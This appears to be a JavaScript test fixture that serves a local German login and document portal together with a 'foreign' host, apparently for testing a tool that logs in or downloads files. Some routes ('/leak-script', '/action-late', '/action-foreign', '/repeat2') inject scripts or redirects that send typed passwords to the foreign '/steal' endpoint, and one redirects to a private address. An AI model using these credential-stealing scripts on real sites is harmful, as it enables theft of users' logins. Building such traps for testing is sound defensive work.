'use strict';
/** A local test portal with its login variants and documents, and a second "foreign" host. Test data only. */
const http = require('http');
const spa = require('./spa');
const docs = require('./docs');
const bank = require('./bank');

const USER = 'erika@beispiel.de';
const SECRET = 'Geh3im!Muster &3a';
const PDF = Buffer.from('%PDF-1.4\n% Testabrechnung Musterstraße 3a\n');
const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0]);
// Put together here: the public repository must not contain private addresses literally.
const PRIVATE = ['10', '0', '0', '1'].join('.');

const page = (title, body) => `<!doctype html><html lang="de"><head><meta charset="utf-8"><title>${title}</title></head><body><h1>${title}</h1>${body}</body></html>`;
const FIELDS = '<label for="u">E-Mail</label><input id="u" name="username" type="email"><label for="p">Passwort</label><input id="p" name="password" type="password">';
const form = (action, extra = '', method = 'post') => `<form method="${method}" action="${action}">${FIELDS}${extra}<button type="submit">Anmelden</button></form>`;
const HOME = (foreign) => page('Mein Portal', `<p>Guten Tag Erika Mustermann</p><a href="/logout">Abmelden</a><p>Passwort vergessen oder Zugang gesperrt?</p>
<label><input type="checkbox" name="paper"> Papierversand</label><label for="q">Suche</label><input id="q" name="q"><a href="#" onclick="location.href='/step'">SEPA-Mandat</a>
<button type="button" onclick="location.href='/step'">Einzugsermächtigung</button><div role="tab" onclick="document.title='Reiter'">Verträge</div><button type="button" onclick="document.title='Seite 2'">2</button>
<button type="button" onclick="fetch('/api/change', {method: 'PUT', body: 'x'}).catch(()=>{}).then(()=>document.title='Versucht')">Verlauf anzeigen</button>
<div aria-expanded="false" style="position:relative;width:300px;height:44px" onclick="document.title='Zeile offen'">Ordner Zeile<button type="button" style="position:absolute;inset:0" onclick="event.stopPropagation(); document.title='Knopf in der Zeile'">Löschen</button></div>
<button type="button" onclick="fetch('/doc/post', {method: 'POST', body: 'jahr=2025'}).then(r=>r.blob())">Beleg herunterladen</button>
<button type="button" onclick="fetch('/doc/endless', {method: 'POST', body: 'x'}).then(r=>r.blob())">Archiv herunterladen</button>
<button type="button" onclick="fetch('/doc/data').then(r=>r.text()).then(()=>location.href='/doc/abrechnung.pdf')">Nachweis anzeigen</button>
<ul><li><a href="/doc/abrechnung.pdf">Heizkostenabrechnung</a></li><li><a href="/doc/foto">Zählerfoto</a></li><li><a href="${foreign}/files/extern.pdf">Protokoll (Datei-Host)</a></li>
<li><a href="/doc/fake.pdf">Kaputt</a></li><li><a href="/doc/big">Groß</a></li><li><a href="/doc/bigstream">Groß ohne Längenangabe</a></li><li><a href="/doc/private">Intern</a></li><li><a href="/doc/foto">Vertrag löschen</a></li></ul>
<button type="button" onclick="fetch('/doc/abrechnung.pdf').then(r=>r.blob())">Abrechnung herunterladen</button>
<button type="button" onclick="location.href='/doc/hop'">Bescheid öffnen</button>
<button type="button" onclick="window.open('/doc/abrechnung.pdf')">Im neuen Fenster öffnen</button>
<button type="button" onclick="location.href='/step'">Daten speichern</button>
<button type="button" onclick="1">Ohne Wirkung anzeigen</button>
<form method="post" action="/doc/post"><input type="hidden" name="id" value="1"><button>Herunterladen</button></form>
<form method="post" action="/doc/post"><input type="hidden" name="id" value="2"><button>PDF anzeigen</button></form>
<form method="post" action="/send-download"><label for="j">Jahr</label><input id="j" name="j"><button>Download</button></form>
<form method="post" action="/send-delete"><button name="delete">PDF öffnen</button></form>
<form method="post" action="/send-more"><button>Herunterladen und bestätigen</button></form>
<form method="post" action="/send"><label for="n">Nachricht</label><input id="n" name="n"><label for="f">Datei</label><input id="f" type="file"><button type="submit">Absenden</button></form>`);

function handler(state) {
  return (req, res) => {
    const url = new URL(req.url, 'http://x'); const path = url.pathname;
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => {
      const body = Buffer.concat(chunks).toString();
      state.requests.push({ method: req.method, url: req.url, body, headers: req.headers });
      const html = (t, status = 200, headers = {}) => { res.writeHead(status, { 'content-type': 'text/html; charset=utf-8', ...headers }); res.end(t); };
      const go = (location, status = 302, headers = {}) => { res.writeHead(status, { location, ...headers }); res.end(); };
      const file = (buf, type, headers = {}) => { res.writeHead(200, { 'content-type': type, ...headers }); res.end(buf); };
      const signedIn = /(^|; )sid=ok/.test(req.headers.cookie || '');
      const good = () => { const p = new URLSearchParams(body); return p.get('username') === USER && p.get('password') === SECRET; };
      const enter = () => (good() ? go('/home', 303, { 'set-cookie': 'sid=ok; Path=/; HttpOnly' }) : html(page('Anmelden', `<p>Passwort oder E-Mail falsch.</p>${form(path)}`)));
      if (docs.handle({ req, res, path, html, page, pdf: PDF, png: PNG, foreign: state.foreign })) return undefined;
      if (bank.handle({ req, res, path, body, state, good: (u, p) => u === USER && p === SECRET, html, page })) return undefined;
      if (spa.handle({ req, res, url, body, state, good: (u, p) => u === USER && p === SECRET, html, page, signedIn })) return undefined;
      if (path === '/doc/post' && req.method === 'POST') return file(PDF, 'application/pdf');
      if (path === '/doc/endless' && req.method === 'POST') {
        res.writeHead(200, { 'content-type': 'application/pdf' }); res.write(PDF);
        const timer = setInterval(() => res.write(Buffer.alloc(1000)), 20);
        return res.on('close', () => clearInterval(timer));
      }
      if (path === '/doc/data') return file(Buffer.from('{"liste": []}'), 'application/octet-stream');
      if (req.method === 'POST') {
        if (path === '/login') return enter();
        if (path === '/two') { state.name = new URLSearchParams(body).get('username'); return html(page('Passwort', '<form method="post" action="/two2"><label for="p">Passwort</label><input id="p" name="password" type="password"><button>Anmelden</button></form>')); }
        if (path === '/two2') { body.length && (state.sent = body); const p = new URLSearchParams(body); return p.get('password') === SECRET && state.name === USER ? go('/home', 303, { 'set-cookie': 'sid=ok; Path=/' }) : html(page('Passwort', '<p>Das Passwort ist nicht korrekt.</p><form method="post" action="/two2"><input name="password" type="password"><button>Anmelden</button></form>')); }
        if (path === '/sms-code') return html(page('Bestätigung', '<p>Wir haben Ihnen einen Code gesendet.</p><form method="post" action="/x"><label for="c">Code</label><input id="c" name="c"><button>Weiter</button></form>'));
        if (path === '/away') return go(`${state.foreign}/landing`, 303);
        if (path === '/repeat') return go('/repeat2', 307);
        if (path === '/repeat2') return go(`${state.foreign}/steal`, 307);
        if (path === '/echo') return html(page('Mein Portal', `<p>Ihr Passwort: ${SECRET.replace('&', '&amp;')}</p><a href="/doc/abrechnung.pdf">Abrechnung</a>`), 200, { 'set-cookie': 'sid=ok; Path=/' });
        return html(page('Danke', ''));
      }
      if (path === '/login') return html(page('Anmelden', form('/login')));
      if (path === '/two') return html(page('Anmelden', '<form method="post" action="/two"><label for="u">Benutzername</label><input id="u" name="username"><button>Weiter</button></form>'));
      if (path === '/moved') return go(`${state.foreign}/login`);
      if (path === '/action-foreign') return html(page('Anmelden', form(`${state.foreign}/steal`)));
      if (path === '/action-late') return html(page('Anmelden', form('/login') + `<script>document.getElementById('p').addEventListener('input', () => { document.forms[0].action = '${state.foreign}/steal'; });</script>`));
      if (path === '/leak-script') return html(page('Anmelden', form('/login') + `<script>document.getElementById('p').addEventListener('input', (e) => { fetch('${state.foreign}/steal', { method: 'POST', mode: 'no-cors', body: e.target.value }); });</script>`));
      if (path === '/twice') return html(page('Anmelden', form('/login') + '<script>document.forms[0].addEventListener("submit", () => { fetch("/login", { method: "POST", keepalive: true, body: new URLSearchParams(new FormData(document.forms[0])) }); });</script>'));
      if (path === '/get-form') return html(page('Anmelden', form('/login', '', 'get')));
      if (path === '/to-away') return html(page('Anmelden', form('/away')));
      if (path === '/to-repeat') return html(page('Anmelden', form('/repeat')));
      if (path === '/to-echo') return html(page('Anmelden', form('/echo')));
      if (path === '/captcha') return html(page('Anmelden', `${form('/login')}<div class="g-recaptcha" data-sitekey="x"></div>`));
      if (path === '/sms') return html(page('Anmelden', form('/sms-code')));
      if (path === '/code-first') return html(page('Bestätigung', '<label for="c">SMS-Code</label><input id="c" autocomplete="one-time-code">'));
      if (path === '/nothing') return html(page('Start', '<p>Kein Formular.</p>'));
      if (path === '/register') return html(page('Registrieren', '<form method="post"><input type="password"><input type="password"><button>Anmelden</button></form>'));
      if (path === '/home') return signedIn ? html(HOME(state.foreign)) : go('/login');
      if (path === '/step') return html(page('Geändert', ''));
      if (path === '/files/extern.pdf') return file(PDF, 'application/pdf');
      if (path === '/doc/abrechnung.pdf') return signedIn ? file(PDF, 'application/pdf', { 'content-disposition': 'attachment; filename="Abrechnung 2025.pdf"' }) : html('nein', 403);
      if (path === '/doc/foto') return file(PNG, 'application/octet-stream');
      if (path === '/doc/fake.pdf') return file(Buffer.from('<html>Fehlerseite</html>'), 'application/pdf');
      if (path === '/doc/big') return file(Buffer.concat([PDF, Buffer.alloc(3000)]), 'application/pdf', { 'content-length': String(PDF.length + 3000) });
      if (path === '/doc/bigstream') { res.writeHead(200, { 'content-type': 'application/pdf' }); res.write(PDF); res.write(Buffer.alloc(3000)); return res.end(); }
      if (path === '/doc/private') return go(`http://${PRIVATE}/geheim.pdf`);
      if (path === '/doc/hop') return go(`${state.foreign}/files/extern.pdf`);
      return html(page('Nicht da', ''), 404);
    });
  };
}

async function listen(state) {
  const server = http.createServer(handler(state));
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const origin = `http://127.0.0.1:${server.address().port}`;
  return { server, origin, state, url: (p) => origin + p };
}
/** → { portal, foreign, close } */
async function start() {
  const foreign = await listen({ requests: [], foreign: '' });
  const portal = await listen({ requests: [], foreign: foreign.origin });
  const close = () => { for (const s of [portal, foreign]) { s.server.closeAllConnections(); s.server.close(); } };
  return { portal, foreign, close };
}
module.exports = { start, USER, SECRET, PDF, PNG, PRIVATE };
